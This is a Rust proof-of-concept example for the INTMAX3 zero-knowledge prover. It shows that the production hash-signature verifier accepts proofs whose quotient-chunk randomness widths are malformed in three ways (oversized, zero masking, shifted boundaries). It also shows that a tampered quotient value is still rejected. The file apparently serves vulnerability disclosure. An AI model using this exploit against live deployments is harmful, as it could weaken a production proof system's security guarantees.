//! PoC: Real INTMAX3 production `verify_hash_sig(RegevSecurityLevel::Production, ...)`
//! accepts proofs whose `commitments.quotient_chunks` violates the matrix-width and
//! boundary invariant in three distinct ways:
//!   1. Oversized 1,024-column flat stream (`rand_lens = [17, 0, 128, 3, 250, 9, 64, 489]`,
//!      vs. honest 96 columns — >10x wider!).
//!   2. Zero random codewords (`rand_lens = [0, 0, 0, 0, 0, 0, 0, 0]`, stripped masking).
//!   3. Non-uniform shifted boundaries at honest total width 96
//!      (`rand_lens = [7, 2, 8, 0, 6, 3, 5, 1]`).
//!
//! Also confirms that mutating `quotient_chunks[0][0]` by +1 is rejected.
//!
//! Run with:
//!   cargo run --release --features poc-p3-qc-rand-lens --example plonky3-hiding-fri-quotient-repartition

use intmax3_zkp::ethereum_types::bytes32::Bytes32;
use intmax3_zkp::ethereum_types::u32limb_trait::U32LimbTrait;
use intmax3_zkp::regev::REGEV_Q;
use intmax3_zkp::regev::hash_sig::{BabyBearSecretKey, SK_LIMBS, decompose_digest_to_limbs};
use intmax3_zkp::regev::transfer_stark::{RegevSecurityLevel, prove_hash_sig, verify_hash_sig};
use p3_batch_stark::proof::BatchProof;
use p3_field_05::PrimeCharacteristicRing;
use regev_plonky3::{Challenge, RegevZkStarkConfig};

fn demo_sk(seed: u64) -> BabyBearSecretKey {
    let mut limbs = [0u32; SK_LIMBS];
    let mut state = seed.wrapping_add(1);
    for limb in &mut limbs {
        state = state.wrapping_mul(6364136223846793005).wrapping_add(1442695040888963407);
        *limb = ((state >> 33) as u32) % REGEV_Q;
    }
    if limbs.iter().all(|&x| x == 0) {
        limbs[0] = 1;
    }
    BabyBearSecretKey::from_canonical_limbs(limbs).expect("valid canonical sk_b")
}

fn demo_digest(byte: u8) -> Bytes32 {
    Bytes32::from_u32_slice(&[0x0a0b_0c00 | byte as u32, 1, 2, 3, 0xffff_ffff, 5, 6, 7]).unwrap()
}

fn main() {
    let sk = demo_sk(0xdead_beef_2026);
    let m = decompose_digest_to_limbs(&demo_digest(0x77));

    let cases: [(&str, Vec<usize>); 3] = [
        ("oversized-1024-col-shifted", vec![17, 0, 128, 3, 250, 9, 64, 489]),
        ("zero-rand-codewords", vec![0, 0, 0, 0, 0, 0, 0, 0]),
        ("same-96-col-shifted-boundaries", vec![7, 2, 8, 0, 6, 3, 5, 1]),
    ];

    for (label, lens) in cases {
        let expected_total_cols: usize = lens.iter().map(|&r| r + 8).sum();
        regev_plonky3::set_poc_qc_rand_lens(Some(lens.clone()));
        let (proof_bytes, pvs) = prove_hash_sig(RegevSecurityLevel::Production, &sk, &m)
            .unwrap_or_else(|e| panic!("{label}: prove_hash_sig failed: {e}"));
        regev_plonky3::set_poc_qc_rand_lens(None);

        // Inspect the actual serialized proof sent to co-signers.
        let decoded: BatchProof<RegevZkStarkConfig> =
            postcard::from_bytes(&proof_bytes).expect("decode BatchProof");
        let actual_rand_lens: Vec<usize> = decoded.opening_proof.0[2]
            .iter()
            .map(|mat| mat[0].len())
            .collect();
        assert_eq!(actual_rand_lens, lens, "{label}: rand_lens must match adversarial widths");

        // Unmodified production INTMAX3 verifier accepts the malformed proof.
        verify_hash_sig(RegevSecurityLevel::Production, &proof_bytes, &pvs)
            .unwrap_or_else(|e| panic!("{label}: verify_hash_sig unexpectedly rejected: {e}"));

        println!(
            "PASS [{label}]: verify_hash_sig(Production) returned Ok(()) | proof={}B | rand_lens={actual_rand_lens:?} | total_qc_cols={expected_total_cols} (honest=96)",
            proof_bytes.len()
        );

        // Negative sanity check: mutating a quotient chunk evaluation causes rejection.
        if label == "same-96-col-shifted-boundaries" {
            let mut tampered = decoded;
            tampered.opened_values.instances[0]
                .base_opened_values
                .quotient_chunks[0][0] += Challenge::ONE;
            let tampered_bytes = postcard::to_allocvec(&tampered).expect("encode tampered");
            assert!(
                verify_hash_sig(RegevSecurityLevel::Production, &tampered_bytes, &pvs).is_err(),
                "tampered quotient evaluation must be rejected"
            );
            println!("SANITY OK: verify_hash_sig(Production) rejected tampered quotient evaluation");
        }
    }
}
